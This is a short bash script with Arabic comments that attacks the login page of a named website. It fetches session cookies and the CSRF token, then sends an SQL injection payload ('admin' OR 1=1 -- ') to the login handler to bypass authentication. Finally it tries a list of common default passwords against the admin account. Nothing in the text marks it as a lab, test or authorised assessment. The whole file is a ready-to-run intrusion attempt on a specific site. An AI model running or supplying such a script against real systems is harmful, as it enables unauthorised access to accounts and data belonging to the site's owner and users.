#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"

echo "=== 1. سحب الكوكيز والتوكن ==="
curl -s -c cookies.txt -A "Mozilla/5.0" "$SITE/login.php" > login.html
CSRF=$(grep -oE 'name="csrf_token"\s+value="[^"]+"' login.html | cut -d'"' -f4 | head -1)
echo "التوكن: $CSRF"

echo -e "\n=== 2. ضربة SQL Injection بصيغة multipart ==="
# نضرب المعالج بنفس الطريقة اللي يرسل بيها المتصفح
RESP=$(curl -s -b cookies.txt -c cookies.txt -A "Mozilla/5.0" -X POST "$SITE/login_process.php" \
  -F "username=admin' OR 1=1 -- " \
  -F "password=admin" \
  -F "csrf_token=$CSRF")
echo "الرد: $RESP"

echo -e "\n=== 3. تجربة كلمات مرور افتراضية ==="
for pass in "admin" "123456" "Admin@123" "admin123"; do
    echo "--- admin / $pass ---"
    R=$(curl -s -b cookies.txt -c cookies.txt -A "Mozilla/5.0" -X POST "$SITE/login_process.php" \
      -F "username=admin" \
      -F "password=$pass" \
      -F "csrf_token=$CSRF")
    echo "$R"
done
